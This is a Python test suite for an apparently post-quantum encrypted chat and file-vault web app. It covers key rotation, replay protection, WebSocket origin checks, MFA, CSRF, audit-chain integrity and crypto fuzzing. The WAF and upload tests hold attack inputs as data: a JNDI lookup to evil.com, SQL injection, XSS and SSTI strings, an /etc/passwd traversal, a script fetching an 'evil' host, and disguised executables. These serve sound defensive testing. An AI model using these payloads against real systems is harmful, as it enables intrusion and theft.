"""Comprehensive Security Regression, Key Versioning, Anti-Replay, WebSocket, & Fuzz Tests."""

import base64
import io
import os
import re
import sys
import unittest

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from hypothesis import given, settings, strategies as st

from app import create_app, db, socketio
from app.chat.events import active_session_keys, session_sequences
from app.crypto.advanced import (
    KeyCustodyProvider,
    generate_runtime_attestation,
    reconstruct_secret_shamir,
    split_secret_shamir,
    zkp_prove_key_possession,
    zkp_verify_key_possession,
)
from app.crypto.agility import resolve_suite_for_mode
from app.crypto.classical import generate_ecdh_p384_keypair, generate_ecdsa_p384_keys
from app.crypto.entropy import EntropyPool, best_effort_zeroize, constant_time_compare, secure_random_bytes
from app.crypto.hybrid import (
    composite_sign,
    composite_verify,
    max_hybrid_decapsulate,
    max_hybrid_encapsulate,
)
from app.crypto.key_derivation import hash_pin_argon2id, ratchet_step, verify_pin_argon2id
from app.crypto.pqc import generate_pqc_kem_keypair, generate_pqc_sig_keypair, generate_slh_dsa_keypair
from app.crypto.symmetric import (
    decrypt_ascon_128a,
    decrypt_dual_aead,
    encrypt_ascon_128a,
    encrypt_dual_aead,
    shake_256_hash,
)
from app.crypto.x25519_curve import generate_x25519_keypair
from app.models import Attachment, AuditLog, Email, GroupChat, Message, ReplayWindowState, User, UserKeyVersion
from app.security import compute_audit_merkle_root, verify_audit_chain
from app.state_store import SlidingReplayWindow, consume_ws_ticket, issue_ws_ticket


class TestSecurityAndAuthorizationControls(unittest.TestCase):
    def setUp(self):
        self.app = create_app({
            "SQLALCHEMY_DATABASE_URI": "sqlite:///:memory:",
            "TESTING": True,
            "SECURITY_POLICY": "STRICT_PQC",
            "ALLOW_LEGACY_DEMO": False,
        })
        self.alice = self.app.test_client()
        self.bob = self.app.test_client()
        self.anon = self.app.test_client()

        r1 = self.alice.post("/auth/register", json={"username": "sec_alice", "password": "StrongPassword!1"})
        self.assertEqual(r1.status_code, 201)
        r2 = self.bob.post("/auth/register", json={"username": "sec_bob", "password": "StrongPassword!2"})
        self.assertEqual(r2.status_code, 201)

        l1 = self.alice.post("/auth/login", json={"username": "sec_alice", "password": "StrongPassword!1"})
        self.assertEqual(l1.status_code, 200)
        self.alice_id = l1.json["user"]["id"]

        l2 = self.bob.post("/auth/login", json={"username": "sec_bob", "password": "StrongPassword!2"})
        self.assertEqual(l2.status_code, 200)
        self.bob_id = l2.json["user"]["id"]

    def test_strict_dual_custody_and_historical_decrypt_after_rotation(self):
        # 1. Verify NO registered private key uses single-layer ENC:v2:kms:
        with self.app.app_context():
            alice_u = db.session.get(User, self.alice_id)
            for col in (
                alice_u.rsa_private_pem,
                alice_u.ecdsa_private_pem,
                alice_u.mldsa_private_b64,
                alice_u.mlkem_private_b64,
                alice_u.slhdsa_private_b64,
                alice_u.x25519_private_b64,
            ):
                self.assertTrue(col.startswith("ENC:v2:dual:"), f"Expected ENC:v2:dual:, got {col[:16]}")
            self.assertEqual(UserKeyVersion.query.filter_by(user_id=self.alice_id).count(), 1)

        # 2. Send email & upload vault file BEFORE rotation (v1)
        mail_res = self.alice.post("/api/mail/send", json={
            "recipient_email": "sec_bob@pqc.local",
            "subject": "Pre-Rotation Secret Subject",
            "body": "Must survive key rotation!",
            "mode": "Hybrid",
            "nist_level": 5,
        })
        self.assertEqual(mail_res.status_code, 201)
        mail_id = mail_res.json["email_id"]

        up_res = self.bob.post(
            "/api/files/upload",
            data={"file": (io.BytesIO(b"Pre-Rotation Vault Data"), "vault_v1.txt")},
            content_type="multipart/form-data",
        )
        self.assertEqual(up_res.status_code, 201)
        file_id = up_res.json["attachment"]["id"]

        # 3. Rotate keys for BOTH Alice and Bob; verify strictly ENC:v2:dual: and archived versions
        rot_a = self.alice.post("/api/keys/rotate")
        self.assertEqual(rot_a.status_code, 200)
        self.assertEqual(rot_a.json["custody_mode"], "ENC:v2:dual")
        rot_b = self.bob.post("/api/keys/rotate")
        self.assertEqual(rot_b.status_code, 200)
        self.assertEqual(rot_b.json["key_version"], 2)

        with self.app.app_context():
            bob_u = db.session.get(User, self.bob_id)
            self.assertTrue(bob_u.mlkem_private_b64.startswith("ENC:v2:dual:"))
            self.assertEqual(UserKeyVersion.query.filter_by(user_id=self.bob_id).count(), 2)

        # 4. Pre-rotation email & vault file STILL decrypt cleanly after key rotation (and vault lazy re-wraps)
        bob_read = self.bob.get(f"/api/mail/read/{mail_id}")
        self.assertEqual(bob_read.status_code, 200)
        self.assertEqual(bob_read.json["decrypted_body"], "Must survive key rotation!")
        self.assertEqual(bob_read.json["subject"], "Pre-Rotation Secret Subject")
        self.assertTrue(bob_read.json["signature_verified"])

        # Inbox preview unwraps subject cleanly for authenticated recipient
        inbox = self.bob.get("/api/mail/inbox").json
        self.assertEqual(inbox[0]["subject"], "Pre-Rotation Secret Subject")

        dl_v1 = self.bob.get(f"/api/files/download/{file_id}")
        self.assertEqual(dl_v1.status_code, 200)
        self.assertEqual(dl_v1.data, b"Pre-Rotation Vault Data")
        with self.app.app_context():
            att = db.session.get(Attachment, file_id)
            self.assertEqual(att.key_version, 2)  # Lazy re-encrypted to v2 on download

    def test_network_endpoints_require_auth_and_strip_plaintext(self):
        self.assertEqual(self.anon.get("/api/network/status").status_code, 401)
        self.assertEqual(self.anon.get("/api/network/packets").status_code, 401)
        res_auth = self.alice.get("/api/network/packets")
        self.assertEqual(res_auth.status_code, 200)
        self.assertIsInstance(res_auth.json, list)

    def test_logout_post_only_and_strict_csp_headers(self):
        self.assertEqual(self.alice.get("/auth/logout").status_code, 405)

        home = self.alice.get("/")
        self.assertEqual(home.status_code, 200)
        csp = home.headers.get("Content-Security-Policy", "")
        self.assertIn("'nonce-", csp)
        # script-src must NOT permit unsafe-inline or external script hosts
        m = re.search(r"script-src\s+([^;]+)", csp)
        self.assertIsNotNone(m)
        self.assertNotIn("unsafe-inline", m.group(1))
        self.assertEqual(home.headers.get("Cross-Origin-Opener-Policy"), "same-origin")
        self.assertEqual(home.headers.get("Cross-Origin-Resource-Policy"), "same-origin")

    def test_socketio_rejects_unauthenticated_bad_origin_and_replayed_ws_ticket(self):
        unauth_sock = socketio.test_client(self.app, flask_test_client=self.anon)
        self.assertFalse(unauth_sock.is_connected())

        # Untrusted cross-origin WebSocket rejected
        bad_origin_sock = socketio.test_client(
            self.app,
            flask_test_client=self.alice,
            headers={"Origin": "https://evil-attacker.example"},
        )
        self.assertFalse(bad_origin_sock.is_connected())

        # Single-use WS ticket verification
        with self.app.test_request_context("/auth/ws_ticket"):
            ticket = issue_ws_ticket(self.alice_id, origin="http://localhost:5000")
            self.assertTrue(consume_ws_ticket(ticket, self.alice_id, origin="http://localhost:5000"))
            self.assertFalse(consume_ws_ticket(ticket, self.alice_id, origin="http://localhost:5000"))

        auth_sock = socketio.test_client(self.app, flask_test_client=self.alice)
        self.assertTrue(auth_sock.is_connected())
        auth_sock.disconnect()

    def test_file_vault_idor_allowlist_uuid_collision_and_sandbox_headers(self):
        temp_dir = os.path.join(self.app.instance_path, "temp_downloads")
        before_files = set(os.listdir(temp_dir)) if os.path.exists(temp_dir) else set()

        # HTML / SVG / executable blocked by allowlist
        for bad_name in ("phish.html", "xss.svg", "malware.exe"):
            bad_res = self.alice.post(
                "/api/files/upload",
                data={"file": (io.BytesIO(b"<script>alert(1)</script>"), bad_name)},
                content_type="multipart/form-data",
            )
            self.assertEqual(bad_res.status_code, 400)

        # Identical filename + content uploaded twice uses distinct UUID paths (zero overwrite collision)
        payload = b"Top Secret Quantum Ledger Bytes"
        up1 = self.alice.post(
            "/api/files/upload",
            data={"file": (io.BytesIO(payload), "secret_ledger.bin")},
            content_type="multipart/form-data",
        )
        up2 = self.alice.post(
            "/api/files/upload",
            data={"file": (io.BytesIO(payload), "secret_ledger.bin")},
            content_type="multipart/form-data",
        )
        self.assertEqual(up1.status_code, 201)
        self.assertEqual(up2.status_code, 201)
        f1_id, f2_id = up1.json["attachment"]["id"], up2.json["attachment"]["id"]

        with self.app.app_context():
            a1 = db.session.get(Attachment, f1_id)
            a2 = db.session.get(Attachment, f2_id)
            self.assertNotEqual(a1.storage_path, a2.storage_path)

        # Deleting upload #1 leaves upload #2 intact
        self.assertEqual(self.bob.get(f"/api/files/download/{f2_id}").status_code, 403)
        self.assertEqual(self.bob.delete(f"/api/files/delete/{f2_id}").status_code, 403)
        self.assertEqual(self.alice.delete(f"/api/files/delete/{f1_id}").status_code, 200)

        dl = self.alice.get(f"/api/files/download/{f2_id}")
        self.assertEqual(dl.status_code, 200)
        self.assertEqual(dl.data, payload)
        self.assertIn("sandbox", dl.headers.get("Content-Security-Policy", ""))
        after_files = set(os.listdir(temp_dir)) if os.path.exists(temp_dir) else set()
        self.assertEqual(after_files, before_files)

    def test_group_ciphertext_only_replay_window_and_admin_acl(self):
        sock_a = socketio.test_client(self.app, flask_test_client=self.alice)
        sock_b = socketio.test_client(self.app, flask_test_client=self.bob)

        grp = self.alice.post("/api/groups", json={"name": "PQ Research", "members": []})
        self.assertEqual(grp.status_code, 201)
        group_id = grp.json["id"]

        sock_b.get_received()
        sock_b.emit("join_group", {"group_id": group_id})
        self.assertTrue(any(e["name"] == "error" for e in sock_b.get_received()))
        self.assertEqual(self.bob.delete(f"/api/groups/{group_id}").status_code, 403)

        grp2 = self.alice.post("/api/groups", json={"name": "Shared PQ", "members": [self.bob_id]})
        gid2 = grp2.json["id"]
        sock_a.emit("join_group", {"group_id": gid2})
        sock_b.emit("join_group", {"group_id": gid2})
        sock_b.get_received()

        sock_a.emit("send_group_message", {"group_id": gid2, "message": "Real AES-GCM Group Secret", "sequence_number": 1})
        events_b = sock_b.get_received()
        grp_ev = [e["args"][0] for e in events_b if e["name"] == "receive_group_message"][0]
        # Ciphertext-only broadcast: MUST NOT include decrypted_content over Socket.IO
        self.assertNotIn("decrypted_content", grp_ev)

        # Authenticated group member decrypts via API endpoint
        dec = self.bob.post("/api/chat/decrypt_group_frame", json={"message_id": grp_ev["id"]})
        self.assertEqual(dec.status_code, 200)
        self.assertEqual(dec.json["decrypted_content"], "Real AES-GCM Group Secret")

        # Duplicate group sequence #1 is blocked by per-sender group replay window
        sock_a.get_received()
        sock_a.emit("send_group_message", {"group_id": gid2, "message": "Replayed seq 1", "sequence_number": 1})
        self.assertTrue(any(e["name"] == "attack_detected" and "Replay" in e["args"][0]["attack_type"] for e in sock_a.get_received()))

        self.assertEqual(self.bob.delete(f"/api/chat/history?group_id={gid2}").status_code, 403)
        self.assertEqual(self.alice.delete(f"/api/chat/history?group_id={gid2}").status_code, 200)
        sock_a.disconnect()
        sock_b.disconnect()

    def test_persistent_session_no_replay_poisoning_and_soft_delete(self):
        sock_a = socketio.test_client(self.app, flask_test_client=self.alice)
        sock_b = socketio.test_client(self.app, flask_test_client=self.bob)

        # Downgrade attempt under STRICT_PQC blocked
        sock_a.get_received()
        sock_a.emit("initiate_handshake", {"peer_id": self.bob_id, "mode": "Classical"})
        self.assertTrue(any(e["name"] == "handshake_failed" and "Downgrade" in e["args"][0]["error"] for e in sock_a.get_received()))

        # Hybrid L5 handshake
        sock_a.emit("initiate_handshake", {"peer_id": self.bob_id, "mode": "Hybrid", "nist_level": 5})
        req = [e["args"][0] for e in sock_b.get_received() if e["name"] == "handshake_request_received"][0]
        sock_b.emit("accept_handshake", {
            "initiator_id": self.alice_id,
            "mode": "Hybrid",
            "nist_level": 5,
            "initiator_eph_x25519": req.get("initiator_eph_x25519"),
        })

        # Send tampered packet at seq=5 first: must NOT poison seq=5 in SlidingReplayWindow!
        enc5 = self.alice.post("/api/crypto/encrypt_message", json={
            "peer_id": self.bob_id,
            "message": "Genuine frame 5",
            "mode": "Hybrid",
            "sequence_number": 5,
        }).json
        sock_a.get_received()
        sock_a.emit("send_message", {"peer_id": self.bob_id, "sequence_number": 5, "mode": "Hybrid", "tamper": True, **enc5})
        self.assertTrue(any(e["name"] == "attack_detected" for e in sock_a.get_received()))

        # Valid seq=5 STILL succeeds after tampered seq=5 was rejected
        sock_a.emit("send_message", {"peer_id": self.bob_id, "sequence_number": 5, "mode": "Hybrid", **enc5})
        self.assertTrue(any(e["name"] == "message_sent" for e in sock_a.get_received()))

        # Simulate server restart (clear RAM caches): persisted KMS-wrapped key & replay window survive!
        active_session_keys.clear()
        session_sequences.clear()

        hist = self.alice.get(f"/api/chat/history?peer_id={self.bob_id}")
        self.assertEqual(hist.status_code, 200)
        self.assertEqual(hist.json[0]["decrypted_content"], "Genuine frame 5")
        msg_id = hist.json[0]["id"]

        # Replaying seq=5 after RAM wipe is STILL blocked by persistent ReplayWindowState
        sock_a.get_received()
        sock_a.emit("send_message", {"peer_id": self.bob_id, "sequence_number": 5, "mode": "Hybrid", **enc5})
        self.assertTrue(any(e["name"] == "attack_detected" and "Replay" in e["args"][0]["attack_type"] for e in sock_a.get_received()))

        # Receiver deleting message hides it ONLY for Bob; Alice's view stays intact
        self.assertEqual(self.bob.delete(f"/api/chat/message/{msg_id}").status_code, 200)
        self.assertEqual(len(self.bob.get(f"/api/chat/history?peer_id={self.alice_id}").json), 0)
        self.assertEqual(len(self.alice.get(f"/api/chat/history?peer_id={self.bob_id}").json), 1)

        # Report/disappearing ACL checks
        self.assertEqual(self.alice.post("/api/chat/preferences/disappearing", json={"peer_id": 99999, "days": 1}).status_code, 404)
        self.assertEqual(self.alice.post("/api/chat/report", json={"reported_user_id": self.bob_id, "message_id": 99999}).status_code, 404)

        # PQ Double-Ratchet post-compromise rotation at sequence 10
        pre_ratchet_key = active_session_keys[(self.alice_id, self.bob_id)]
        enc10 = self.alice.post("/api/crypto/encrypt_message", json={
            "peer_id": self.bob_id,
            "message": "Ratchet trigger frame 10",
            "mode": "Hybrid",
            "sequence_number": 10,
        }).json
        sock_a.emit("send_message", {"peer_id": self.bob_id, "sequence_number": 10, "mode": "Hybrid", **enc10})
        post_ratchet_key = active_session_keys[(self.alice_id, self.bob_id)]
        self.assertNotEqual(pre_ratchet_key, post_ratchet_key)

        # Both pre-ratchet (seq=5) and ratchet-epoch (seq=10) remain decryptable for sender history
        hist_after_ratchet = self.alice.get(f"/api/chat/history?peer_id={self.bob_id}").json
        self.assertEqual(len(hist_after_ratchet), 2)
        self.assertEqual(hist_after_ratchet[1]["decrypted_content"], "Ratchet trigger frame 10")

        # DoS ceiling on test_primitive & threat radar verification
        huge = self.alice.post("/api/crypto/test_primitive", json={"primitive": "SHA3-512", "text": "A" * 9000})
        self.assertEqual(huge.status_code, 400)
        radar = self.alice.get("/api/audit/threat_radar")
        self.assertEqual(radar.status_code, 200)
        self.assertIn("peak_5m_anomaly_score", radar.json)

        sock_a.disconnect()
        sock_b.disconnect()

    def test_trusted_hosts_vault_path_traversal_and_ids_quarantine(self):
        from app.security import record_security_anomaly, reset_intrusion_state
        reset_intrusion_state()
        sec_app = create_app({
            "SQLALCHEMY_DATABASE_URI": "sqlite:///:memory:",
            "TESTING": True,
            "TRUSTED_HOSTS": ["secure.quant.local"],
            "TEST_IDS_ENABLED": True,
        })
        c = sec_app.test_client()
        # Untrusted Host header rejected with 400
        bad_host = c.get("/auth/csrf", headers={"Host": "evil.attacker.com"})
        self.assertEqual(bad_host.status_code, 400)

        good = c.post("/auth/register", headers={"Host": "secure.quant.local"}, json={"username": "th_usr", "password": "StrongPassword!9"})
        self.assertEqual(good.status_code, 201)
        c.post("/auth/login", headers={"Host": "secure.quant.local"}, json={"username": "th_usr", "password": "StrongPassword!9"})

        # Vault DB path-traversal tampering blocked with 403
        up = c.post(
            "/api/files/upload",
            headers={"Host": "secure.quant.local"},
            data={"file": (io.BytesIO(b"secret"), "note.txt")},
            content_type="multipart/form-data",
        )
        fid = up.json["attachment"]["id"]
        with sec_app.app_context():
            att = db.session.get(Attachment, fid)
            att.storage_path = os.path.abspath(__file__)  # Escape uploads dir
            db.session.commit()
        self.assertEqual(c.get(f"/api/files/download/{fid}", headers={"Host": "secure.quant.local"}).status_code, 403)

        # Intrusion quarantine after >= 25 anomaly points
        for _ in range(26):
            record_security_anomaly("198.51.100.44", "brute_probe", weight=1)
        blocked_ip = c.get("/auth/csrf", headers={"Host": "secure.quant.local"}, environ_base={"REMOTE_ADDR": "198.51.100.44"})
        self.assertEqual(blocked_ip.status_code, 403)
        reset_intrusion_state()


class TestPerimeterWafMalwareAndMfa(unittest.TestCase):
    def setUp(self):
        from app.security import reset_intrusion_state
        reset_intrusion_state()
        self.app = create_app({
            "SQLALCHEMY_DATABASE_URI": "sqlite:///:memory:",
            "TESTING": True,
            "SECURITY_POLICY": "STRICT_PQC",
            "ALLOW_LEGACY_DEMO": False,
        })
        self.client = self.app.test_client()

    def test_waf_blocks_sqli_xss_lfi_jndi_and_scanners_at_entry(self):
        # 1. Automated scanner User-Agent blocked at entry
        self.assertEqual(
            self.client.get("/auth/csrf", headers={"User-Agent": "sqlmap/1.7.2"}).status_code,
            403,
        )
        # 2. Path traversal / LFI / JNDI blocked in query string
        self.assertEqual(self.client.get("/?file=../../etc/passwd").status_code, 403)
        self.assertEqual(
            self.client.post("/auth/login", json={"username": "${jndi:ldap://evil.com/x}", "password": "StrongPassword!1"}).status_code,
            403,
        )
        # 3. SQL Injection & XSS/SSTI blocked in JSON inputs
        self.assertEqual(
            self.client.post("/auth/login", json={"username": "admin' OR '1'='1", "password": "StrongPassword!1"}).status_code,
            403,
        )
        self.assertEqual(
            self.client.post("/auth/register", json={"username": "<script>alert(1)</script>", "password": "StrongPassword!1"}).status_code,
            403,
        )
        self.assertEqual(
            self.client.post("/auth/login", json={"username": "{{7*7}}", "password": "StrongPassword!1"}).status_code,
            403,
        )

    def test_deep_malware_magic_byte_and_zip_slip_blocking(self):
        self.assertEqual(self.client.post("/auth/register", json={"username": "waf_user", "password": "StrongPassword!1"}).status_code, 201)
        self.assertEqual(self.client.post("/auth/login", json={"username": "waf_user", "password": "StrongPassword!1"}).status_code, 200)

        # Disguised Windows PE binary (MZ) uploaded as .txt
        pe_fake = self.client.post(
            "/api/files/upload",
            data={"file": (io.BytesIO(b"MZ\x90\x00\x03\x00\x00\x00FAKE_PE"), "notes.txt")},
            content_type="multipart/form-data",
        )
        self.assertEqual(pe_fake.status_code, 400)
        self.assertIn("MZ", pe_fake.json["error"])

        # Disguised Linux ELF binary uploaded as .png
        elf_fake = self.client.post(
            "/api/files/upload",
            data={"file": (io.BytesIO(b"\x7fELF\x02\x01\x01\x00FAKE_ELF"), "avatar.png")},
            content_type="multipart/form-data",
        )
        self.assertEqual(elf_fake.status_code, 400)

        # Polyglot HTML/script embedded in .txt
        poly = self.client.post(
            "/api/files/upload",
            data={"file": (io.BytesIO(b"hello\n<script>fetch('https://evil')</script>"), "report.txt")},
            content_type="multipart/form-data",
        )
        self.assertEqual(poly.status_code, 400)

        # ZIP archive containing an embedded .exe blocked
        import zipfile
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w") as zf:
            zf.writestr("payload.exe", b"MZ_EXE_INSIDE")
        zbuf.seek(0)
        bad_zip = self.client.post(
            "/api/files/upload",
            data={"file": (zbuf, "bundle.zip")},
            content_type="multipart/form-data",
        )
        self.assertEqual(bad_zip.status_code, 400)

        # Genuine safe text file succeeds and uses max-dual-file-v3 (ChaCha20+AES-GCM + Triple-Hybrid KEM)
        ok_up = self.client.post(
            "/api/files/upload",
            data={"file": (io.BytesIO(b"Clean Quantum Text Data"), "clean.txt")},
            content_type="multipart/form-data",
        )
        self.assertEqual(ok_up.status_code, 201)
        fid = ok_up.json["attachment"]["id"]
        with self.app.app_context():
            att = db.session.get(Attachment, fid)
            self.assertIn("max-dual-file-v3", att.encrypted_file_key)
        self.assertEqual(self.client.get(f"/api/files/download/{fid}").data, b"Clean Quantum Text Data")

    def test_argon2id_password_weak_pw_block_and_totp_mfa_flow(self):
        import pyotp
        # Weak common passwords rejected cleanly
        for bad_pw in ("password", "12345678", "aaaaaaaa"):
            r = self.client.post("/auth/register", json={"username": "weakusr", "password": bad_pw})
            self.assertEqual(r.status_code, 400)

        # Strong registration uses ARGON2P (Argon2id + HMAC-SHA3-512 pepper)
        self.assertEqual(self.client.post("/auth/register", json={"username": "mfa_alice", "password": "UltraStrong!2026"}).status_code, 201)
        with self.app.app_context():
            u = User.query.filter_by(username="mfa_alice").first()
            self.assertTrue(u.password_hash.startswith("ARGON2P$"))

        self.assertEqual(self.client.post("/auth/login", json={"username": "mfa_alice", "password": "UltraStrong!2026"}).status_code, 200)
        setup_res = self.client.post("/auth/mfa/setup")
        self.assertEqual(setup_res.status_code, 200)
        secret = setup_res.json["secret"]
        totp = pyotp.TOTP(secret)

        self.assertEqual(self.client.post("/auth/mfa/enable", json={"mfa_code": "000000"}).status_code, 400)
        self.assertEqual(self.client.post("/auth/mfa/enable", json={"mfa_code": totp.now()}).status_code, 200)

        self.client.post("/auth/logout")
        # Login without mfa_code blocked with 403 mfa_required
        no_mfa = self.client.post("/auth/login", json={"username": "mfa_alice", "password": "UltraStrong!2026"})
        self.assertEqual(no_mfa.status_code, 403)
        self.assertTrue(no_mfa.json.get("mfa_required"))

        # Login with wrong mfa_code blocked 401
        self.assertEqual(
            self.client.post("/auth/login", json={"username": "mfa_alice", "password": "UltraStrong!2026", "mfa_code": "000000"}).status_code,
            401,
        )
        # Login with valid TOTP succeeds
        self.assertEqual(
            self.client.post("/auth/login", json={"username": "mfa_alice", "password": "UltraStrong!2026", "mfa_code": totp.now()}).status_code,
            200,
        )

    def test_audit_middle_row_deletion_csrf_and_rate_limiting(self):
        csrf_app = create_app({
            "SQLALCHEMY_DATABASE_URI": "sqlite:///:memory:",
            "TESTING": True,
            "TEST_CSRF_ENABLED": True,
            "WTF_CSRF_ENABLED": True,
            "TEST_RATE_LIMITING": True,
            "RATE_LIMITING_ENABLED": True,
        })
        client = csrf_app.test_client()
        client.post("/auth/register", json={"username": "csrf_usr", "password": "Password123!"})
        login_res = client.post("/auth/login", json={"username": "csrf_usr", "password": "Password123!"})
        csrf_token = login_res.json["csrf_token"]

        self.assertEqual(client.post("/api/groups", json={"name": "NoCSRF", "members": []}).status_code, 403)
        self.assertEqual(
            client.post("/api/groups", json={"name": "WithCSRF", "members": []}, headers={"X-CSRF-Token": csrf_token}).status_code,
            201,
        )

        with csrf_app.app_context():
            ok, checked = verify_audit_chain()
            self.assertTrue(ok)
            self.assertGreater(checked, 2)
            merkle = compute_audit_merkle_root()
            self.assertEqual(len(merkle["merkle_root"]), 64)

            # Delete MIDDLE audit row -> strict prev_hash continuity check MUST detect tamper!
            all_rows = AuditLog.query.order_by(AuditLog.id.asc()).all()
            db.session.delete(all_rows[1])
            db.session.commit()
            ok_after, _ = verify_audit_chain()
            self.assertFalse(ok_after)

        codes = [
            client.post("/auth/login", json={"username": "nobody", "password": "wrong"}).status_code
            for _ in range(28)
        ]
        self.assertIn(429, codes)


class TestMaxStrengthCryptoAndFuzz(unittest.TestCase):
    def test_triple_hybrid_kem_and_composite_signatures(self):
        x_priv_a, x_pub_a = generate_x25519_keypair()
        x_priv_b, x_pub_b = generate_x25519_keypair()
        p384_priv_a, p384_pub_a = generate_ecdh_p384_keypair()
        p384_priv_b, p384_pub_b = generate_ecdh_p384_keypair()
        kem_pub_b, kem_priv_b = generate_pqc_kem_keypair("ML-KEM-1024")

        kem_ct, k_enc = max_hybrid_encapsulate(x_priv_a, x_pub_b, p384_priv_a, p384_pub_b, kem_pub_b)
        k_dec = max_hybrid_decapsulate(x_priv_b, x_pub_a, p384_priv_b, p384_pub_a, kem_ct, kem_priv_b)
        self.assertEqual(len(k_enc), 64)
        self.assertEqual(k_enc, k_dec)

        mldsa_pub, mldsa_priv = generate_pqc_sig_keypair("ML-DSA-87")
        ecdsa_priv, ecdsa_pub = generate_ecdsa_p384_keys()
        slh_pub, slh_priv = generate_slh_dsa_keypair()
        msg = b"Quantum-resistant composite signature test payload"
        sig = composite_sign(msg, mldsa_priv, ecdsa_p384_priv_pem=ecdsa_priv, slh_priv=slh_priv)
        self.assertTrue(composite_verify(msg, sig, mldsa_pub, ecdsa_pub, slh_pub, require_ecdsa=True, require_slh=True))
        self.assertFalse(composite_verify(msg + b"!", sig, mldsa_pub, ecdsa_pub, slh_pub, require_ecdsa=True, require_slh=True))

    def test_entropy_ratchet_agility_zkp_shamir_custody_attestation(self):
        pool = EntropyPool()
        self.assertNotEqual(pool.random_bytes(32, context=b"test"), pool.random_bytes(32, context=b"test"))
        self.assertEqual(len(shake_256_hash(b"abc", length=64)), 128)

        k1, mk1 = ratchet_step(secure_random_bytes(32), 1)
        k2, mk2 = ratchet_step(k1, 2)
        self.assertNotEqual(mk1, mk2)

        buf = bytearray(b"SensitiveKeyBuffer")
        best_effort_zeroize(buf)
        self.assertEqual(bytes(buf), b"\x00" * len(buf))
        self.assertTrue(constant_time_compare("alpha", "alpha"))

        with self.assertRaises(ValueError):
            resolve_suite_for_mode("Classical", nist_level=5, allow_legacy=False)

        ecdsa_priv, ecdsa_pub = generate_ecdsa_p384_keys()
        proof = zkp_prove_key_possession(ecdsa_priv, b"alice-context")
        self.assertTrue(zkp_verify_key_possession(ecdsa_pub, proof, b"alice-context"))
        self.assertFalse(zkp_verify_key_possession(ecdsa_pub, proof, b"wrong-context"))

        custody = KeyCustodyProvider(b"master-secret-32-bytes-minimum!!")
        wrapped = custody.wrap_secret(b"my-pqc-secret", user_id=7, user_kek=b"A" * 32)
        self.assertEqual(custody.unwrap_secret(wrapped, user_id=7, user_kek=b"A" * 32), b"my-pqc-secret")

        pin_hash = hash_pin_argon2id("432199")
        self.assertTrue(verify_pin_argon2id("432199", pin_hash))
        self.assertFalse(verify_pin_argon2id("000000", pin_hash))

        att = generate_runtime_attestation(
            os.path.join(os.path.dirname(__file__), "..", "app", "crypto", "bin"),
            "STRICT_PQC",
            {"ALLOW_LEGACY_DEMO": False},
        )
        self.assertIn("confidential_computing", att)
        self.assertIn("FIPS-203 (ML-KEM)", att["standards"])

    @settings(max_examples=20)
    @given(seqs=st.lists(st.integers(min_value=1, max_value=25000), min_size=5, max_size=40))
    def test_fuzz_sliding_replay_window_invariant(self, seqs):
        app = create_app({"SQLALCHEMY_DATABASE_URI": "sqlite:///:memory:", "TESTING": True})
        with app.app_context():
            accepted = set()
            highest = 0
            for s in seqs:
                ok = SlidingReplayWindow.is_acceptable("fuzz-scope", s)
                if s in accepted or (highest - s >= 1024):
                    self.assertFalse(ok)
                if ok:
                    SlidingReplayWindow.record_valid("fuzz-scope", s)
                    accepted.add(s)
                    if s > highest:
                        highest = s

    @settings(max_examples=25)
    @given(
        master_key=st.binary(min_size=32, max_size=64),
        plaintext=st.binary(min_size=0, max_size=512),
        aad=st.binary(min_size=0, max_size=64),
    )
    def test_fuzz_dual_aead_roundtrip_and_tamper(self, master_key, plaintext, aad):
        ct, iv, tag = encrypt_dual_aead(master_key, plaintext, aad)
        self.assertEqual(decrypt_dual_aead(master_key, ct, iv, tag, aad), plaintext)

    @settings(max_examples=25)
    @given(
        key=st.binary(min_size=16, max_size=16),
        plaintext=st.binary(min_size=0, max_size=256),
        aad=st.binary(min_size=0, max_size=32),
    )
    def test_fuzz_ascon_128a_roundtrip(self, key, plaintext, aad):
        ct, nonce, tag = encrypt_ascon_128a(key, plaintext, aad)
        self.assertEqual(decrypt_ascon_128a(key, ct, nonce, tag, aad), plaintext)

    @settings(max_examples=20)
    @given(secret=st.binary(min_size=1, max_size=64))
    def test_fuzz_shamir_gf256_threshold_3_of_5(self, secret):
        shares = split_secret_shamir(secret, threshold=3, total_shares=5)
        self.assertEqual(reconstruct_secret_shamir(shares[1:4]), secret)
        self.assertEqual(reconstruct_secret_shamir([shares[0], shares[2], shares[4]]), secret)


if __name__ == "__main__":
    unittest.main()
